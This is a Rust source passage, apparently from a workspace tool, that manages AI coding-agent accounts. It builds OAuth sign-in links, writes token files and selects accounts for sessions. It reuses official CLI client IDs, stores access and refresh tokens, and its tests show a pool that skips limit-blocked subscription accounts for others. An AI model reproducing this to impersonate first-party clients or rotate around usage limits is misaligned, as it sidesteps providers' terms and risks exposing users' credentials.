        Account { id: format!("{provider}-1"), provider: provider.into(), kind: kind.into(), label: "t".into(), created_at: String::new(), env_keys: env_keys.iter().map(|s| s.to_string()).collect(), files: files.iter().map(|s| s.to_string()).collect(), imported_from: None, pool: false, stamp: 0, models: Vec::new(), ..Default::default() }
    }

    #[test]
    fn claude_subscription_pins_config_dir_and_drops_gate() {
        let (env, unset) = session_env(&acc("claude", "subscription", &[".credentials.json"], &[]), &HashMap::new());
        assert_eq!(env.get("CLAUDE_CONFIG_DIR").map(String::as_str), Some("/home/coder/.cloudos/accounts/claude-1"));
        assert_eq!(unset, vec!["ANTHROPIC_BASE_URL", "ANTHROPIC_AUTH_TOKEN", "ANTHROPIC_API_KEY"]);
    }

    #[test]
    fn api_key_keeps_its_own_vars() {
        let env = HashMap::from([("ANTHROPIC_API_KEY".to_string(), "sk".to_string()), ("ANTHROPIC_BASE_URL".to_string(), "https://openrouter.ai/api".to_string())]);
        let (out, unset) = session_env(&acc("claude", "api_key", &[], &["ANTHROPIC_API_KEY", "ANTHROPIC_BASE_URL"]), &env);
        assert_eq!(out.len(), 2);
        assert_eq!(unset, vec!["ANTHROPIC_AUTH_TOKEN"], "only what the account does not set is taken off");
    }

    #[test]
    fn antigravity_home_and_models() {
        let (env, unset) = session_env(&acc("antigravity", "subscription", &["home.tgz"], &[]), &HashMap::from([("GEMINI_API_KEY".to_string(), "k".to_string())]));
        assert_eq!(env.get("HOME").map(String::as_str), Some("/home/coder/.cloudos/accounts/antigravity-1"));
        assert_eq!(unset, vec!["GEMINI_BASE_URL", "GOOGLE_GEMINI_BASE_URL"], "the key is set by the environment — the other variables of the gate are taken off");
        assert_eq!(parse_agy_models("Fetching available models...\ngemini-3.1-pro-high\tGemini 3.1 Pro (High)\ngemini-3.8-flash-low\tGemini 3.8 Flash (Low)\n"), vec!["gemini-3.1-pro-high", "gemini-3.8-flash-low"]);
        assert!(parse_agy_models("Error: Please sign in to view available models. Launch the CLI without arguments to sign in.").is_empty());
        let txt = "Signing in...Your browser should open automatically. If not:\nhttps://accounts.google.com/o/oauth2/auth?access_type=offline&client_id=1\n071006060591-x.apps.googleusercontent.com&code_challenge=abc&redirect_uri=https%3A%2F%2Fantigravity.google%2Foauth-callback&state=HMnw\nCopy and paste the URL or click on the link below:\n→ Click here to authenticate\n";
        assert_eq!(agy_link_from(txt).unwrap(), "https://accounts.google.com/o/oauth2/auth?access_type=offline&client_id=1071006060591-x.apps.googleusercontent.com&code_challenge=abc&redirect_uri=https%3A%2F%2Fantigravity.google%2Foauth-callback&state=HMnw");
        assert!(agy_link_from("Select login method:\n> 1. Google OAuth\n").is_none());
        assert!(AGY_EXCLUDES.contains(&".gemini/config") && AGY_EXCLUDES.contains(&"*.db"));
        for sample in [&b""[..], b"a", b"ab", b"abc", b"\x00\xff\x10\x80tar"] { assert_eq!(b64std_decode(&b64std(sample)).unwrap(), sample); }
        assert_eq!(b64std(b"hello"), "aGVsbG8=");
    }

    #[test]
    fn antigravity_conversation_takes_a_free_pool_account_first() {
        let agy = |id: &str, pool: bool, created: &str| Account { id: id.into(), provider: "antigravity".into(), kind: "subscription".into(), label: id.into(), created_at: created.into(), env_keys: vec![], files: vec!["home.tgz".into()], imported_from: None, pool, stamp: 0, models: Vec::new(), ..Default::default() };
        let mut claude = acc("claude", "subscription", &[".credentials.json"], &[]); claude.pool = true; claude.created_at = "2026-11-09T00:00:00Z".into();
        let list = vec![agy("g-old", true, "2026-11-01T00:00:00Z"), agy("g-mid", true, "2026-11-02T00:00:00Z"), agy("g-new", false, "2026-11-03T00:00:00Z"), claude];
        let id = |a: Option<Account>| a.map(|a| a.id);
        assert_eq!(id(agy_default_account(&list, &|_| false)).as_deref(), Some("g-old"), "a free pool account first — the oldest, agy reports no usage — not the newest outside the pool");
        assert_eq!(id(agy_default_account(&list, &|x| x == "g-old")).as_deref(), Some("g-mid"), "a blocked one is passed over");
        assert_eq!(id(agy_default_account(&list, &|x| x != "g-new")).as_deref(), Some("g-new"), "the pool blocked whole — the newest free account outside it");
        assert!(agy_default_account(&list, &|_| true).is_none(), "every one blocked — the gate");
        // without a pool: the newest account, as before the pool — unless it is blocked
        let plain: Vec<Account> = list.iter().cloned().map(|mut a| { a.pool = false; a }).collect();
        assert_eq!(id(agy_default_account(&plain, &|_| false)).as_deref(), Some("g-new"));
        assert_eq!(id(agy_default_account(&plain, &|x| x == "g-new")).as_deref(), Some("g-mid"));
        // no Antigravity account: the gate; another engine's account is never taken
        assert!(agy_default_account(&list[3..], &|_| false).is_none());
    }

    #[test]
    fn the_account_named_for_a_projects_antigravity_run_is_the_one_its_conversation_gets() {
        let agy = |id: &str, pool: bool, created: &str| Account { id: id.into(), provider: "antigravity".into(), kind: "subscription".into(), label: id.into(), created_at: created.into(), env_keys: vec![], files: vec!["home.tgz".into()], imported_from: None, pool, stamp: 0, models: Vec::new(), ..Default::default() };
        let claude = acc("claude", "subscription", &[".credentials.json"], &[]);
        let proxy = acc("openrouter", "proxy", &[], &["OPENAI_BASE_URL"]);
        let list = vec![agy("g-old", true, "2026-11-01T00:00:00Z"), agy("g-new", false, "2026-11-03T00:00:00Z"), claude.clone(), proxy.clone()];
        let free = |_: &str| false;
        // no default of the project: what `agy_default_account` gives — a free pool account first
        assert_eq!(agy_account_of_project(None, &list, &free).as_deref(), Some("g-old"));
        // the project's default is an Antigravity sign-in: it is the one, in the pool or not, blocked or not (a limit moves
        // the conversation later, the start does not look at it)
        assert_eq!(agy_account_of_project(Some("g-new"), &list, &free).as_deref(), Some("g-new"));
        assert_eq!(agy_account_of_project(Some("g-new"), &list, &|x| x == "g-new").as_deref(), Some("g-new"));
        // a proxy made the default carries every engine; a Claude sign-in carries nothing for agy — the pool's choice instead
        assert_eq!(agy_account_of_project(Some(&proxy.id), &list, &free).as_deref(), Some(proxy.id.as_str()));
        assert_eq!(agy_account_of_project(Some(&claude.id), &list, &free).as_deref(), Some("g-old"));
        // a default that names no account any more stays, as `session_create` leaves it
        assert_eq!(agy_account_of_project(Some("gone"), &list, &free).as_deref(), Some("gone"));
        // nothing of Antigravity's and no default that carries it, or every sign-in blocked: none — the gate
        assert!(agy_account_of_project(Some(&claude.id), &list[2..], &free).is_none());
        assert!(agy_account_of_project(None, &list, &|_| true).is_none());
    }

    /// DeepSeek Harness: a key account gives the process its key and nothing else — the harness's home is the adapter's
    /// to choose —, takes no gate variable out, and the newest free key is the one a conversation starts on.
    #[test]
    fn a_deepseek_key_is_the_account_of_the_harness() {
        let mut key = acc("deepseek", "api_key", &[], &["DEEPSEEK_API_KEY"]);
        let env: HashMap<String, String> = [("DEEPSEEK_API_KEY".to_string(), "sk-1".to_string())].into();
        let (out, unset) = session_env(&key, &env);
        assert_eq!((out, unset), (env, Vec::<String>::new()), "the gate's variables stay: the adapter decides the route by the key");
        key.id = "ds-old".into(); key.created_at = "2026-12-01T00:00:00Z".into();
        let newer = Account { id: "ds-new".into(), created_at: "2026-12-20T00:00:00Z".into(), ..key.clone() };
        let no_key = Account { id: "ds-proxy".into(), created_at: "2026-12-21T00:00:00Z".into(), env_keys: vec!["DEEPSEEK_BASE_URL".into()], ..key.clone() };
        let claude = acc("claude", "subscription", &[".credentials.json"], &[]);
        let all = [key.clone(), newer.clone(), no_key, claude];
        assert_eq!(newest_deepseek_key(&all, &|_| false).map(|a| a.id).as_deref(), Some("ds-new"));
        assert_eq!(newest_deepseek_key(&all, &|id| id == "ds-new").map(|a| a.id).as_deref(), Some("ds-old"), "a key a limit blocks is passed over");
        assert!(newest_deepseek_key(&all[2..], &|_| false).is_none());
        // … and no other engine's: a project's default that is a DeepSeek key does not ride along with their conversations
        for engine in ["claude", "codex", "pi", "omp", "antigravity", ""] { assert!(key_of_another_engine(engine, "deepseek"), "{engine}"); }
        assert!(!key_of_another_engine("dsh", "deepseek") && !key_of_another_engine("claude", "claude") && !key_of_another_engine("codex", "gate"));
    }

    #[test]
    fn codex_home_for_codex_files() {
        let (env, unset) = session_env(&acc("codex", "subscription", &["auth.json"], &[]), &HashMap::new());
        assert_eq!(env.get("CODEX_HOME").map(String::as_str), Some("/home/coder/.cloudos/accounts/codex-1"));
        assert_eq!(unset, vec!["OPENAI_BASE_URL", "OPENAI_API_KEY"]);
    }

    #[test]
    fn gate_proxy_overrides_nothing_else() {
        let env = HashMap::from([("ANTHROPIC_BASE_URL".to_string(), "http://llm.gate".to_string()), ("ANTHROPIC_AUTH_TOKEN".to_string(), "t".to_string())]);
        let (out, unset) = session_env(&acc("gate", "proxy", &[], &["ANTHROPIC_BASE_URL", "ANTHROPIC_AUTH_TOKEN"]), &env);
        assert_eq!(out.len(), 2);
        assert!(unset.is_empty());
    }
}


// ---- Claude sign-in by link and code (OAuth with PKCE, as Claude Code itself does) ---- The core builds an
// authorization link with a redirect to the code page (`platform.claude.com/oauth/code/callback`): the owner opens it on any
// device, signs in, copies the shown `code#state` and pastes it into the UI; the core exchanges the code for tokens at
// `platform.claude.com/v1/oauth/token` and saves `.credentials.json` in the Claude Code format as a subscription account.
pub const CLAUDE_CLIENT_ID: &str = "9d1c250a-e61b-44d9-88ed-5944d1962f5e";
pub const CLAUDE_AUTHORIZE_URL: &str = "https://claude.com/cai/oauth/authorize";
pub const CLAUDE_TOKEN_URL: &str = "https://platform.claude.com/v1/oauth/token";
pub const CLAUDE_MANUAL_REDIRECT: &str = "https://platform.claude.com/oauth/code/callback";
pub const CLAUDE_SCOPES: &str = "org:create_api_key user:profile user:inference user:sessions:claude_code user:mcp_servers user:file_upload user:plugins";
const OAUTH_PENDING_KEY: &str = "accounts.oauth.pending";
// ---- ChatGPT (Codex) sign-in by link: device-code, like `codex login --device-auth`
// ---- The core asks auth.openai.com for a one-time code, the owner opens the device page on any device and enters the code; the
// core polls the issuance, exchanges the authorization_code for tokens (the device redirect, PKCE is provided by the server) and
// saves `auth.json` in the Codex CLI format (auth_mode chatgpt, tokens.id_token/access_token/refresh_token/account_id) as a
// subscription account.
pub const CODEX_CLIENT_ID: &str = "app_EMoamEEZ73f0CkXaXp7hrann";
pub const CODEX_DEVICE_USERCODE_URL: &str = "https://auth.openai.com/api/accounts/deviceauth/usercode";
pub const CODEX_DEVICE_TOKEN_URL: &str = "https://auth.openai.com/api/accounts/deviceauth/token";
pub const CODEX_DEVICE_VERIFY_URL: &str = "https://auth.openai.com/codex/device";
pub const CODEX_DEVICE_REDIRECT: &str = "https://auth.openai.com/deviceauth/callback";
pub const CODEX_TOKEN_URL: &str = "https://auth.openai.com/oauth/token";
// ---- OAuth links: sign in in the browser, then the address from the address bar
// (localhost:<port>/…?code=…&state=…) ----
pub const CODEX_AUTHORIZE_URL: &str = "https://auth.openai.com/oauth/authorize";
pub const CODEX_OAUTH_REDIRECT: &str = "http://localhost:1455/auth/callback";
pub const CLAUDE_CB_REDIRECT: &str = "http://localhost:54545/callback";
/// The device code lives 15 minutes (auth.openai.com returns expires_at; we keep our own
/// limit too).
const CODEX_DEVICE_TTL: u64 = 15 * 60;

fn b64url_decode(s: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() * 3 / 4);
    let mut buf: u32 = 0; let mut bits = 0;
    for c in s.bytes() {
        let v = match c { b'A'..=b'Z' => c - b'A', b'a'..=b'z' => c - b'a' + 26, b'0'..=b'9' => c - b'0' + 52, b'-' | b'+' => 62, b'_' | b'/' => 63, b'=' => continue, _ => return None } as u32;
        buf = (buf << 6) | v; bits += 6;
        if bits >= 8 { bits -= 8; out.push((buf >> bits) as u8 & 0xff); }
    }
    Some(out)
}

/// Useful OpenAI id_token claims: email, chatgpt_account_id, chatgpt_plan_type (as in Codex CLI `token_data.rs`).
pub fn codex_id_claims(jwt: &str) -> (Option<String>, Option<String>, Option<String>) {
    // the token may come from a workspace (a sign-in file taken back): parsed within a value budget
    let payload = jwt.split('.').nth(1).and_then(b64url_decode).and_then(|b| crate::agentd::bounded_json(&b, LOGIN_JSON_NODES_MAX).ok()).unwrap_or(Value::Null);
    let email = payload.get("email").and_then(|v| v.as_str()).or_else(|| payload.pointer("/https:~1~1api.openai.com~1profile/email").and_then(|v| v.as_str())).map(str::to_string);
    let auth = payload.get("https://api.openai.com/auth");
    let account = auth.and_then(|a| a.get("chatgpt_account_id")).and_then(|v| v.as_str()).map(str::to_string);
    let plan = auth.and_then(|a| a.get("chatgpt_plan_type")).and_then(|v| v.as_str()).map(str::to_string);
    (email, account, plan)
}

/// RFC 3339 UTC from unix seconds (the core has no chrono):
/// `2026-09-30T10:20:30Z`.
pub fn rfc3339_utc(secs: u64) -> String {
    let days = secs / 86400; let rem = secs % 86400;
    // civil_from_days (Howard Hinnant)
    let z = days as i64 + 719468; let era = z.div_euclid(146097); let doe = z.rem_euclid(146097);
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365; let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100); let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1; let m = if mp < 10 { mp + 3 } else { mp - 9 }; let y = if m <= 2 { y + 1 } else { y };
    format!("{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}Z", rem / 3600, rem % 3600 / 60, rem % 60)
}

/// Freshness mark of a sign-in file: Codex — `last_refresh` (RFC 3339) or the access token `exp`, Claude —
/// `claudeAiOauth.expiresAt` (ms); greater is newer. Without recognized fields — 0.
pub fn login_stamp(provider: &str, v: &Value) -> u64 {
    match provider {
        "codex" | "openai" => {
            let last = v.get("last_refresh").and_then(|s| s.as_str()).and_then(parse_rfc3339_utc).unwrap_or(0);
            let exp = v.pointer("/tokens/access_token").and_then(|s| s.as_str()).map(|t| jwt_claims(t).get("exp").and_then(|e| e.as_u64()).unwrap_or(0)).unwrap_or(0);
            last.max(exp)
        }
        "claude" | "anthropic" => v.pointer("/claudeAiOauth/expiresAt").and_then(|e| e.as_u64()).map(|ms| ms / 1000).unwrap_or(0),
        _ => 0,
    }
}

/// Unix seconds from RFC 3339 UTC (`2026-09-30T10:20:30Z`, fractional seconds and a `+00:00` offset allowed);
/// otherwise None.
pub fn parse_rfc3339_utc(s: &str) -> Option<u64> {
    let s = s.trim(); if s.len() < 19 { return None; }
    let num = |a: usize, b: usize| s.get(a..b)?.parse::<i64>().ok();
    let (y, m, d, hh, mm, ss) = (num(0, 4)?, num(5, 7)?, num(8, 10)?, num(11, 13)?, num(14, 16)?, num(17, 19)?);
    let mut rest = &s[19..];
    if rest.starts_with('.') { let end = rest[1..].find(|c: char| !c.is_ascii_digit()).map(|i| i + 1).unwrap_or(rest.len()); rest = &rest[end..]; }
    let offset = match rest { "" | "Z" | "z" => 0, r => { let sign = if r.starts_with('-') { -1 } else { 1 }; let r = r.trim_start_matches(['+', '-']); let (oh, om) = r.split_once(':')?; sign * (oh.parse::<i64>().ok()? * 3600 + om.parse::<i64>().ok()? * 60) } };
    // days_from_civil (Howard Hinnant)
    let (y, m) = if m <= 2 { (y - 1, m + 9) } else { (y, m - 3) };
    let era = y.div_euclid(400); let yoe = y.rem_euclid(400); let doy = (153 * m + 2) / 5 + d - 1; let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let days = era * 146097 + doe - 719468;
    let secs = days * 86400 + hh * 3600 + mm * 60 + ss - offset;
    u64::try_from(secs).ok()
}

/// JWT payload without signature verification (like codex_id_claims, but any fields), within a value budget.
fn jwt_claims(jwt: &str) -> Value {
    let Some(p) = jwt.split('.').nth(1) else { return Value::Null };
    b64url_decode(p).and_then(|b| crate::agentd::bounded_json(&b, LOGIN_JSON_NODES_MAX).ok()).unwrap_or(Value::Null)
}

/// Codex CLI `auth.json` from the token endpoint answer (the `AuthDotJson` format of codex-rs/login: auth_mode, OPENAI_API_KEY, tokens,
/// last_refresh).
pub fn codex_auth_json(tok: &Value, now_secs: u64) -> Result<(String, Option<String>, Option<String>)> {
    let id_token = tok.get("id_token").and_then(|v| v.as_str()).ok_or_else(|| anyhow!(said!("the answer has no id_token")))?;
    let access = tok.get("access_token").and_then(|v| v.as_str()).ok_or_else(|| anyhow!(said!("the answer has no access_token")))?;
    let refresh = tok.get("refresh_token").and_then(|v| v.as_str()).unwrap_or("");
    let (email, account_id, plan) = codex_id_claims(id_token);
    let o = json!({ "auth_mode": "chatgpt", "OPENAI_API_KEY": Value::Null, "tokens": { "id_token": id_token, "access_token": access, "refresh_token": refresh, "account_id": account_id }, "last_refresh": rfc3339_utc(now_secs) });
    Ok((serde_json::to_string(&o)?, email, plan))
}

/// Standard base64 (the agy home directory archive in the store)
pub fn b64std(b: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((b.len() + 2) / 3 * 4);
    for chunk in b.chunks(3) {
        let n = (chunk[0] as u32) << 16 | (*chunk.get(1).unwrap_or(&0) as u32) << 8 | *chunk.get(2).unwrap_or(&0) as u32;
        out.push(T[(n >> 18) as usize & 63] as char); out.push(T[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 { T[(n >> 6) as usize & 63] as char } else { '=' });
        out.push(if chunk.len() > 2 { T[n as usize & 63] as char } else { '=' });
    }
    out
}
pub fn b64std_decode(s: &str) -> Option<Vec<u8>> {
    let val = |c: u8| -> Option<u32> { Some(match c { b'A'..=b'Z' => c - b'A', b'a'..=b'z' => c - b'a' + 26, b'0'..=b'9' => c - b'0' + 52, b'+' => 62, b'/' => 63, _ => return None } as u32) };
    let bytes: Vec<u8> = s.bytes().filter(|c| !c.is_ascii_whitespace() && *c != b'=').collect();
    let mut out = Vec::with_capacity(bytes.len() * 3 / 4);
    for chunk in bytes.chunks(4) {
        let mut n = 0u32; for (i, c) in chunk.iter().enumerate() { n |= val(*c)? << (18 - 6 * i); }
        out.push((n >> 16) as u8);
        if chunk.len() > 2 { out.push((n >> 8) as u8); }
        if chunk.len() > 3 { out.push(n as u8); }
    }
    Some(out)
}

fn b64url(b: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::with_capacity((b.len() + 2) / 3 * 4);
    for chunk in b.chunks(3) {
        let n = (chunk[0] as u32) << 16 | (*chunk.get(1).unwrap_or(&0) as u32) << 8 | *chunk.get(2).unwrap_or(&0) as u32;
        out.push(T[(n >> 18) as usize & 63] as char); out.push(T[(n >> 12) as usize & 63] as char);
        if chunk.len() > 1 { out.push(T[(n >> 6) as usize & 63] as char); }
        if chunk.len() > 2 { out.push(T[n as usize & 63] as char); }
    }
    out
}

fn now_secs() -> u64 { std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0) }

fn rand_b64(n: usize) -> String {
    use rand::RngCore;
    let mut b = vec![0u8; n];
    rand::rng().fill_bytes(&mut b);
    b64url(&b)
}

/// Claude authorization link with PKCE; the verifier waits for the code under its `state`
/// (for at most `OAUTH_PENDING_TTL_SECS`).
pub fn oauth_authorize_url(verifier: &str, state: &str) -> String {
    use sha2::{Digest, Sha256};
    let challenge = b64url(&Sha256::digest(verifier.as_bytes()));
    format!("{CLAUDE_AUTHORIZE_URL}?code=true&client_id={CLAUDE_CLIENT_ID}&response_type=code&redirect_uri={}&scope={}&code_challenge={challenge}&code_challenge_method=S256&state={state}",
        urlencoding::encode(CLAUDE_MANUAL_REDIRECT), urlencoding::encode(CLAUDE_SCOPES).replace("%20", "+"))
}

/// Codex OAuth link with PKCE and a return to localhost:1455 (parameters as in Codex CLI).
pub fn codex_authorize_url(verifier: &str, state: &str) -> String {
    use sha2::{Digest, Sha256};
    let challenge = b64url(&Sha256::digest(verifier.as_bytes()));
    format!("{CODEX_AUTHORIZE_URL}?client_id={CODEX_CLIENT_ID}&response_type=code&redirect_uri={}&scope={}&state={state}&code_challenge={challenge}&code_challenge_method=S256&prompt=login&id_token_add_organizations=true&codex_cli_simplified_flow=true",
        urlencoding::encode(CODEX_OAUTH_REDIRECT), urlencoding::encode("openid email profile offline_access").replace("%20", "+"))
}

/// Claude OAuth link with a return to localhost:54545, instead of the code
/// page.
pub fn claude_authorize_url_cb(verifier: &str, state: &str) -> String {
    use sha2::{Digest, Sha256};
    let challenge = b64url(&Sha256::digest(verifier.as_bytes()));
    format!("{CLAUDE_AUTHORIZE_URL}?code=true&client_id={CLAUDE_CLIENT_ID}&response_type=code&redirect_uri={}&scope={}&code_challenge={challenge}&code_challenge_method=S256&state={state}",
        urlencoding::encode(CLAUDE_CB_REDIRECT), urlencoding::encode(CLAUDE_SCOPES).replace("%20", "+"))
}

/// Parsing what the owner pasted: the address after sign-in (`http://localhost:…/…?code=…&state=…`), `code#state` or a bare
/// code. Returns (code, state): the state the input carries itself — it names the pending sign-in (the owner may paste the
/// address of an earlier link than the latest one) — else `fallback_state`.
pub fn parse_callback_input(raw: &str, fallback_state: &str) -> Result<(String, String)> {
    let raw = raw.trim();
    if raw.is_empty() { bail!(said!("the code is empty")); }
    if raw.starts_with("http://") || raw.starts_with("https://") {
        let q = raw.split_once('?').map(|(_, q)| q).unwrap_or("");
        let q = q.split_once('#').map(|(q, _)| q).unwrap_or(q);
        let mut code = String::new(); let mut state = String::new(); let mut err = String::new();
        for kv in q.split('&') {
            let (k, v) = kv.split_once('=').unwrap_or((kv, ""));
            let v = urlencoding::decode(v).map(|c| c.into_owned()).unwrap_or_else(|_| v.to_string());
            match k { "code" => code = v, "state" => state = v, "error" | "error_description" => { if err.is_empty() { err = v } }, _ => {} }
        }
        if !err.is_empty() { bail!(said!("the provider returned an error: {err}")); }
        if code.is_empty() { bail!(said!("the address has no code — copy the whole address as it is shown after the sign-in")); }
        let state = if state.trim().is_empty() { fallback_state.trim().to_string() } else { state.trim().to_string() };
        return Ok((code, state));
    }
    match raw.split_once('#') {
        Some((c, st)) if !st.trim().is_empty() => Ok((c.trim().to_string(), st.trim().to_string())),
        Some((c, _)) => Ok((c.trim().to_string(), fallback_state.trim().to_string())),
        None => Ok((raw.to_string(), fallback_state.trim().to_string())),
    }
}

/// How long a pending sign-in by link waits for its code or address.
pub const OAUTH_PENDING_TTL_SECS: u64 = 30 * 60;
/// How long a pending sign-in claimed for its exchange (`oauth_exchange`) stays claimed: an older claim is of an
/// exchange that never finished, and the sign-in is free again.
pub const OAUTH_CLAIM_SECS: u64 = 60;

/// Drop the pending sign-ins older than `OAUTH_PENDING_TTL_SECS` (or without a time); true when some were dropped.
pub fn oauth_pending_prune(pending: &mut serde_json::Map<String, Value>, now: u64) -> bool {
    let n = pending.len();
    pending.retain(|_, v| v.get("at").and_then(Value::as_u64).is_some_and(|a| now.saturating_sub(a) < OAUTH_PENDING_TTL_SECS));
    pending.len() != n
}

fn oauth_pending_lock() -> &'static std::sync::Mutex<()> {
    static L: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    L.get_or_init(Default::default)
}

/// `.credentials.json` in the Claude Code format from the token endpoint answer and, when it was read, the OAuth
/// profile of the new token (`claude_plan`).
pub fn credentials_from_token(tok: &Value, profile: Option<&Value>) -> Result<String> {
    let access = tok.get("access_token").and_then(|v| v.as_str()).ok_or_else(|| anyhow!(said!("the answer has no access_token")))?;
    let refresh = tok.get("refresh_token").and_then(|v| v.as_str()).unwrap_or("");
    let expires_in = tok.get("expires_in").and_then(|v| v.as_u64()).unwrap_or(3600);
    let scopes: Vec<&str> = tok.get("scope").and_then(|v| v.as_str()).map(|s| s.split_whitespace().collect()).unwrap_or_default();
    let now_ms = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0);
    let mut o = json!({ "claudeAiOauth": { "accessToken": access, "refreshToken": refresh, "expiresAt": now_ms + expires_in * 1000, "scopes": scopes } });
    let (sub, tier) = claude_plan(tok, profile);
    if let Some(t) = sub { o["claudeAiOauth"]["subscriptionType"] = json!(t); }
    if let Some(t) = tier { o["claudeAiOauth"]["rateLimitTier"] = json!(t); }
    Ok(serde_json::to_string(&o)?)
}

/// The plan of a Claude sign-in as Claude Code keeps it in `.credentials.json`: `subscriptionType` (`max`, `pro`, `team`,
/// `enterprise` — Claude Code's names for `organization_type` `claude_max`, …; another type is left out) and
/// `rateLimitTier` (`rate_limit_tier` as it is). From the organization of the profile answer when the profile was read
/// — authoritative for both — else from the organization of the token answer.
pub fn claude_plan(tok: &Value, profile: Option<&Value>) -> (Option<String>, Option<String>) {
    let org = profile.and_then(|p| p.get("organization")).filter(|o| o.is_object()).or_else(|| tok.get("organization"));
    let field = |k: &str| org.and_then(|o| o.get(k)).and_then(Value::as_str).map(str::trim).filter(|s| !s.is_empty() && s.len() <= 100 && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-'));
    let sub = field("organization_type").and_then(|t| match t { "claude_max" => Some("max"), "claude_pro" => Some("pro"), "claude_team" => Some("team"), "claude_enterprise" => Some("enterprise"), _ => None });
    (sub.map(str::to_string), field("rate_limit_tier").map(str::to_string))
}

/// The identity and the e-mail of a Claude sign-in by link: from the profile answer where it names them
/// (the profile wins), else from the token answer (`account.uuid`, `organization.uuid`, `account.email_address`).
pub fn claude_identity_of_answers(tok: &Value, profile: Option<&Value>) -> (Option<String>, Option<String>) {
    let pick = |ptrs: &[&str]| ptrs.iter().find_map(|p| profile.and_then(|v| v.pointer(p)).and_then(Value::as_str).filter(|s| !s.trim().is_empty()))
        .or_else(|| ptrs.iter().find_map(|p| tok.pointer(p).and_then(Value::as_str).filter(|s| !s.trim().is_empty())));
    let ident = claude_identity(pick(&["/organization/uuid"]), pick(&["/account/uuid"]));
    (ident, identity_part(pick(&["/account/email", "/account/email_address"])).map(str::to_string))
}

#[cfg(test)]
fn test_provider_bases() -> &'static std::sync::Mutex<HashMap<std::path::PathBuf, String>> {
    static B: std::sync::OnceLock<std::sync::Mutex<HashMap<std::path::PathBuf, String>>> = std::sync::OnceLock::new();
    B.get_or_init(Default::default)
}

pub enum DevicePoll { Wait, Done(Value), Error(String) }

#[derive(Debug, Deserialize)]
pub struct OauthFinish {
    pub state: String,
    /// the code from the page (a whole `code#state` is
    /// accepted too)
    pub code: String,
    pub label: Option<String>,
}

impl Service {
    /// The address of a provider endpoint the core calls (`real`, a constant of this file or limits.rs); in a test, the
    /// same path on a local listener put in for this installation (`set_test_provider_base`).
    pub(crate) fn provider_url(&self, real: &str) -> String {
        #[cfg(test)]
        if let Some(base) = test_provider_bases().lock().unwrap().get(&self.cfg.state_dir) {
            return format!("{base}/{}", real.splitn(4, '/').nth(3).unwrap_or(""));
        }
        // (a test that put no provider in reaches none)
        if cfg!(test) { return format!("http://127.0.0.1:9/{}", real.splitn(4, '/').nth(3).unwrap_or("")) }
        real.to_string()
    }

    #[cfg(test)]
    pub(crate) fn set_test_provider_base(&self, base: &str) {
        test_provider_bases().lock().unwrap().insert(self.cfg.state_dir.clone(), base.trim_end_matches('/').to_string());
    }

    /// Change the pending sign-ins by link under one lock: those older than `OAUTH_PENDING_TTL_SECS` are dropped on
    /// every access; `f` says whether it changed anything.
    fn oauth_pending_change<T>(&self, f: impl FnOnce(&mut serde_json::Map<String, Value>) -> (T, bool)) -> Result<T> {
        let _g = oauth_pending_lock().lock().unwrap_or_else(|e| e.into_inner());
        let mut pending = match self.store.get_kv(OAUTH_PENDING_KEY)? { Some(Value::Object(m)) => m, _ => serde_json::Map::new() };
        let pruned = oauth_pending_prune(&mut pending, now_secs());
        let (out, changed) = f(&mut pending);
        if pruned || changed { self.store.put_kv(OAUTH_PENDING_KEY, &Value::Object(pending))?; }
        Ok(out)
    }
    fn oauth_pending_put(&self, state: &str, entry: Value) -> Result<()> {
        self.oauth_pending_change(|m| { m.insert(state.to_string(), entry); ((), true) })
    }
    fn oauth_pending_remove(&self, state: &str) -> Result<()> {
        self.oauth_pending_change(|m| { let had = m.remove(state).is_some(); ((), had) })
    }

    /// The Claude OAuth profile of a fresh access token (`/api/oauth/profile` — the call Claude Code makes
    /// right after the token exchange): the account, the organization and its plan. Advisory: none when it fails.
    async fn claude_profile(&self, access: &str) -> Option<Value> {
        let http = reqwest::Client::builder().timeout(std::time::Duration::from_secs(10)).build().ok()?;
        let r = http.get(self.provider_url(crate::limits::ANTHROPIC_PROFILE_URL)).bearer_auth(access).header("anthropic-beta", "oauth-2025-04-20").header("Accept", "application/json").send().await.ok()?;
        if !r.status().is_success() { return None }
        let b = r.bytes().await.ok()?;
        if b.len() > 64 << 10 { return None }
        crate::agentd::bounded_json(&b, LOGIN_JSON_NODES_MAX).ok()
    }

    /// Sign-in link: Claude — authorization with PKCE and a code from the page; Codex — a one-time device code
    /// (device-code).
    pub async fn oauth_start(&self, provider: &str) -> Result<Value> { self.oauth_start_for(provider, None).await }

    /// Antigravity sign-in by link: the same Google OAuth of agy itself, but the terminal is hidden — the core starts agy
    /// under the sign-in directory, picks "Google OAuth", pulls the link out of the terminal text; the owner pastes the code
    /// from the page into the UI, the core hands it to agy and waits until the sign-in watcher imports the account. Pending
    /// holds the terminal and the directory.
    pub async fn oauth_start_agy(&self, project: &str) -> Result<Value> {
        let stamp = now_secs();
        let dir = format!("/home/coder/.cloudos/logins/antigravity-{stamp}");
        let cmd = format!("mkdir -p {dir} && export HOME={dir} && agy; echo; echo \"[exit: $?]\"; sleep 1");
        let client = self.agentd_client(project).await?;
        // the terminal's id goes into addresses, a kv key and the pending sign-in: one that is not plain stops here
        let pty = crate::agentd::created(client.pty_create(&json!({ "cmd": ["bash", "-lic", cmd], "cwd": "/home/coder", "title": t!("Antigravity sign-in (by link)"), "cols": 200, "rows": 50 })).await?)?;
